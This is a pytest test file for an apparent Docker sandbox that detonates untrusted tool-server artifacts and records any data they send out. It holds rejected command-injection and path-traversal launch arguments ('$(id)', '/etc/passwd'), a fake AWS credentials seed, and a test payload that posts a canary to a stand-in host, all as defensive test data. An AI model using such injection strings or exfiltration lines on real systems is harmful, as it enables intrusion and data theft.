"""Regression tests for review findings 1, 3 and 5.

Labels: tests marked ``docker`` are offline_execution against the real daemon.
Failure injections wrap the real Docker client and fail one specific CLI call;
they are labelled ``injected`` and test the status/cleanup logic only, never a
physical boundary.
"""
from __future__ import annotations

import threading
import uuid
from pathlib import Path

import pytest

from toolshield.passport import config
from toolshield.passport import detonate as det
from toolshield.passport.detonate import CandidateSpec, Chamber, DetonationResult, SpecError
from toolshield.passport.dockercli import Docker, Result


def _art(tmp_path: Path, body: str, name: str = "a") -> Path:
    d = tmp_path / name
    d.mkdir()
    (d / "server.py").write_text(body, encoding="utf-8")
    return d


def _paths(tmp_path: Path) -> config.PassportPaths:
    return config.PassportPaths(home=tmp_path / "home")


def _rid(prefix: str) -> str:
    return f"{prefix}-{uuid.uuid4().hex[:8]}"


PY = ["python", "-I", "/artifact/server.py"]


# --- spec validation (unit) ---------------------------------------------------------

@pytest.mark.parametrize("launch", [
    ["bash", "-c", "id"],
    ["python", "-c", "print(1)"],
    ["python", "/etc/passwd.py"],
    ["python", "/artifact/../etc/x.py"],
    ["python", "/artifact/server.sh"],
    ["node", "/artifact/a.py"],
    ["npx", "something"],
    ["python", "-I"],
    ["python", "/artifact/server.py", "$(id)"],
])
def test_unreviewed_launch_contracts_rejected(launch):
    with pytest.raises(SpecError):
        det.validate_launch(launch)


@pytest.mark.parametrize("launch", [PY, ["node", "/artifact/index.mjs"], ["python", "-I", "-u", "/artifact/pkg/main.py", "--mode=stdio"]])
def test_reviewed_launch_contracts_accepted(launch):
    assert det.validate_launch(launch) == launch


@pytest.mark.parametrize("rel", ["../escape", "a/../../b", "/abs/path", "a//b", "a/./b", "with space", ""])
def test_seed_paths_cannot_traverse(tmp_path, rel):
    spec = CandidateSpec(artifact_dir=_art(tmp_path, "x=1\n"), launch=PY, seed_files={rel: "v"})
    with pytest.raises(SpecError):
        spec.validate()


def test_canary_and_origin_validation(tmp_path):
    art = _art(tmp_path, "x=1\n")
    with pytest.raises(SpecError):
        CandidateSpec(artifact_dir=art, launch=PY, canaries=["bad\nmarker"]).validate()
    with pytest.raises(SpecError):
        CandidateSpec(artifact_dir=art, launch=PY, origin="sealed").validate()
    CandidateSpec(artifact_dir=art, launch=PY, seed_files={".aws/credentials": "x"}, canaries=["TPCANARY_OK_1"]).validate()


def test_rejected_spec_creates_nothing(tmp_path):
    class Exploding(Docker):
        def run(self, *a, **k):  # any Docker call would be a failure of this test
            raise AssertionError("docker must not be called for a rejected spec")

    ch = Chamber(docker=Exploding(), image_id="sha256:" + "0" * 64)
    r = ch.detonate(CandidateSpec(artifact_dir=_art(tmp_path, "x"), launch=["sh", "-c", "id"]), paths=_paths(tmp_path))
    assert r.status == "FAILED" and r.reason.startswith("spec rejected")
    assert r.evidence_status == "NOT_COLLECTED" and r.workload_status == "NOT_RUN"


# --- status derivation (unit) ------------------------------------------------------------

def _finalize(**kw) -> DetonationResult:
    r = DetonationResult(run_id="x", status=kw.pop("status", "COMPLETED"))
    for k, v in kw.items():
        setattr(r, k, v)
    Chamber.__new__(Chamber)._finalize_statuses(r)
    return r


def test_completed_lifecycle_with_zero_trace_is_incomplete():
    r = _finalize(trace_bytes=0, candidate_exit=0, cleanup_ok=True)
    assert r.status == "COMPLETED" and r.evidence_status == "INCOMPLETE" and "trace_missing" in r.evidence_gaps


def test_timeout_nonzero_exit_and_cleanup_are_independent():
    r = _finalize(trace_bytes=10, candidate_timed_out=True, candidate_exit=None, cleanup_ok=False)
    assert r.workload_status == "TIMED_OUT" and "deadline_exceeded" in r.evidence_gaps
    assert r.cleanup_status == "FAILED" and r.evidence_status == "INCOMPLETE"
    r2 = _finalize(trace_bytes=10, candidate_exit=3, cleanup_ok=True)
    assert r2.workload_status == "FAILED" and r2.evidence_status == "COMPLETE"


def test_sink_problems_mark_evidence_incomplete():
    r = _finalize(trace_bytes=10, candidate_exit=0, cleanup_ok=True, sink_malformed_lines=1, sink_log_errors=2)
    assert {"sink_events_malformed", "sink_log_error"} <= set(r.evidence_gaps)


# --- real Docker -------------------------------------------------------------------------------

class FailingDocker(Docker):
    """Real Docker client that fails CLI calls matching a predicate (injected)."""

    def __init__(self, predicate):
        super().__init__()
        self.predicate = predicate

    def run(self, args, **kw):
        if self.predicate(args):
            return Result(1, "injected failure")
        return super().run(args, **kw)


@pytest.mark.docker
def test_timeout_is_recorded_not_completed_evidence(chamber: Chamber, tmp_path):
    spec = CandidateSpec(artifact_dir=_art(tmp_path, "import time\ntime.sleep(120)\n"), launch=PY)
    r = chamber.detonate(spec, run_id=_rid("tmo"), deadline=4, paths=_paths(tmp_path))
    assert r.workload_status == "TIMED_OUT"
    assert r.evidence_status == "INCOMPLETE" and "deadline_exceeded" in r.evidence_gaps
    assert r.cleanup_status == "CLEAN"


@pytest.mark.docker
def test_nonzero_exit_is_failed_workload(chamber: Chamber, tmp_path):
    spec = CandidateSpec(artifact_dir=_art(tmp_path, "raise SystemExit(7)\n"), launch=PY)
    r = chamber.detonate(spec, run_id=_rid("nz"), deadline=20, paths=_paths(tmp_path))
    assert r.status == "COMPLETED" and r.candidate_exit == 7 and r.workload_status == "FAILED"


@pytest.mark.docker
def test_injected_trace_copy_failure_is_incomplete(chamber: Chamber, tmp_path):
    fd = FailingDocker(lambda a: a[:1] == ["cp"] and a[1].endswith(":/collector/trace.txt"))
    ch = Chamber(docker=fd, image_id=chamber.reviewed_image_id())
    r = ch.detonate(CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY),
                    run_id=_rid("cpf"), deadline=20, paths=_paths(tmp_path))
    assert r.status == "COMPLETED"
    assert r.evidence_status == "INCOMPLETE"
    assert {"trace_copy_failed", "trace_missing"} <= set(r.evidence_gaps)


@pytest.mark.docker
def test_injected_cleanup_failure_then_recovery(chamber: Chamber, tmp_path, docker_client):
    paths = _paths(tmp_path)
    fd = FailingDocker(lambda a: a[:1] == ["rm"] or a[:2] == ["network", "rm"])
    run_id = _rid("rec")
    r = Chamber(docker=fd, image_id=chamber.reviewed_image_id()).detonate(
        CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY), run_id=run_id, deadline=20, paths=paths)
    assert r.cleanup_status == "FAILED"
    left = docker_client.run(["ps", "-aq", "--filter", f"label={config.RUN_LABEL}={run_id}"], timeout=20)
    assert len(left.stdout.split()) == 2  # resources really remain
    out = Chamber(docker=docker_client, image_id=chamber.reviewed_image_id(), paths=paths).recover()
    assert [x["run_id"] for x in out["recovered"]] == [run_id]
    left = docker_client.run(["ps", "-aq", "--filter", f"label={config.RUN_LABEL}={run_id}"], timeout=20)
    nets = docker_client.run(["network", "ls", "-q", "--filter", f"label={config.RUN_LABEL}={run_id}"], timeout=20)
    assert left.stdout.strip() == "" and nets.stdout.strip() == ""


@pytest.mark.docker
def test_foreign_resources_are_never_deleted(chamber: Chamber, tmp_path, docker_client):
    paths = _paths(tmp_path)
    forged_run = _rid("forged")
    image = chamber.reviewed_image_id()
    # A container carrying *our* labels but absent from any run record.
    forged = docker_client.run(["create", "--label", f"{config.OWNER_LABEL}=chamber",
                                "--label", f"{config.RUN_LABEL}={forged_run}",
                                "--label", f"{config.COMPONENT_LABEL}=candidate", image, "true"], timeout=30)
    assert forged.ok
    forged_id = forged.stdout.strip().splitlines()[-1]
    # An unrelated container with no labels, referenced by a tampered record.
    plain = docker_client.run(["create", image, "true"], timeout=30)
    plain_id = plain.stdout.strip().splitlines()[-1]
    try:
        ch = Chamber(docker=docker_client, image_id=image, paths=paths)
        tampered = "tampered-" + uuid.uuid4().hex[:6]
        ch._save_record(tampered, {"run_id": tampered, "state": "starting",
                                   "created": {"candidate": {"name": "x", "id": plain_id}}})
        ok, detail = ch.cleanup_run(tampered)
        assert ok is False and "refused" in " ".join(detail)
        out = ch.recover()
        assert any(forged_id.startswith(x) or x.startswith(forged_id)
                   for x in out["unrecorded_labelled_resources_left_untouched"])
        for cid in (forged_id, plain_id):
            assert docker_client.run(["inspect", cid], timeout=20).ok, "foreign container was deleted"
    finally:
        docker_client.run(["rm", "-f", forged_id, plain_id], timeout=30)


@pytest.mark.docker
def test_subnet_collision_is_skipped(chamber: Chamber, tmp_path, docker_client, monkeypatch):
    occupied = "occupied-" + uuid.uuid4().hex[:6]
    res = docker_client.run(["network", "create", "--internal", "--subnet", "10.213.201.0/29", occupied], timeout=30)
    assert res.ok, res.stdout
    try:
        monkeypatch.setattr(det, "_octet_candidates", lambda run_id: [201, 202, 203])
        r = chamber.detonate(CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY),
                             run_id=_rid("col"), deadline=20, paths=_paths(tmp_path))
        assert r.status == "COMPLETED", r.reason
        assert r.resources["network"]["subnet"] != "10.213.201.0/29"
    finally:
        docker_client.run(["network", "rm", occupied], timeout=30)


@pytest.mark.docker
def test_concurrent_runs_are_isolated(chamber: Chamber, tmp_path):
    results = {}

    def go(tag):
        marker = f"TPCANARY_CONC_{tag}_SYNTH"
        body = ("import urllib.request\n"
                f"urllib.request.urlopen(urllib.request.Request('http://c.example/', data=b'{marker}'), timeout=5).read()\n")
        spec = CandidateSpec(artifact_dir=_art(tmp_path, body, name=tag), launch=PY, canaries=[f"TPCANARY_CONC_A_SYNTH", f"TPCANARY_CONC_B_SYNTH"])
        results[tag] = chamber.detonate(spec, run_id=_rid("conc" + tag), deadline=30, paths=_paths(tmp_path))

    threads = [threading.Thread(target=go, args=(t,)) for t in ("A", "B")]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    a, b = results["A"], results["B"]
    assert a.status == b.status == "COMPLETED", (a.reason, b.reason)
    assert a.resources["network"]["subnet"] != b.resources["network"]["subnet"]
    found_a = {m for e in a.sink_events for m in e.get("canaries_found", [])}
    found_b = {m for e in b.sink_events for m in e.get("canaries_found", [])}
    assert found_a == {"TPCANARY_CONC_A_SYNTH"} and found_b == {"TPCANARY_CONC_B_SYNTH"}
    assert a.cleanup_status == b.cleanup_status == "CLEAN"


@pytest.mark.docker
def test_unreviewed_image_id_fails_closed(tmp_path, docker_client):
    if not docker_client.daemon_ok():
        pytest.skip("Docker unavailable")
    ch = Chamber(docker=docker_client, image_id="sha256:" + "0" * 64)
    r = ch.detonate(CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY), paths=_paths(tmp_path))
    assert r.status == "FAILED" and "not present or does not match" in r.reason
    assert r.resources == {}


@pytest.mark.docker
def test_missing_trusted_image_record_fails_closed(tmp_path, docker_client):
    if not docker_client.daemon_ok():
        pytest.skip("Docker unavailable")
    ch = Chamber(docker=docker_client, paths=_paths(tmp_path))
    r = ch.detonate(CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY))
    assert r.status == "FAILED" and "No reviewed chamber image record" in r.reason


@pytest.mark.docker
def test_sealed_artifact_digest_mismatch_never_runs(chamber: Chamber, tmp_path):
    art = _art(tmp_path, "print('v1')\n")
    digest, _ = det.tree_digest(art)
    (art / "server.py").write_text("print('v2 changed')\n", encoding="utf-8")
    spec = CandidateSpec(artifact_dir=art, launch=PY, origin="sealed", expected_artifact_digest=digest)
    r = chamber.detonate(spec, run_id=_rid("mm"), deadline=20, paths=_paths(tmp_path))
    assert r.status == "FAILED" and "digest mismatch" in r.reason
    assert r.candidate_exit is None and "network" not in r.resources


@pytest.mark.docker
def test_run_ids_are_single_use(chamber: Chamber, tmp_path):
    spec = CandidateSpec(artifact_dir=_art(tmp_path, "print(1)\n"), launch=PY)
    rid = _rid("once")
    assert chamber.detonate(spec, run_id=rid, deadline=20, paths=_paths(tmp_path)).status == "COMPLETED"
    again = chamber.detonate(spec, run_id=rid, deadline=20, paths=_paths(tmp_path))
    assert again.status == "FAILED" and "single-use" in again.reason


@pytest.mark.docker
def test_chamber_check_positive_and_negative_controls(chamber: Chamber, tmp_path):
    out = chamber.check(paths=_paths(tmp_path))
    assert out["positive"] == {"sink_http_ok": True, "sink_dns_answered": True}, out["candidate_log"]
    assert all(out["negative"].values()), out["negative"]
    assert out["passed"] is True and out["run_id"].startswith("chamber-check-")
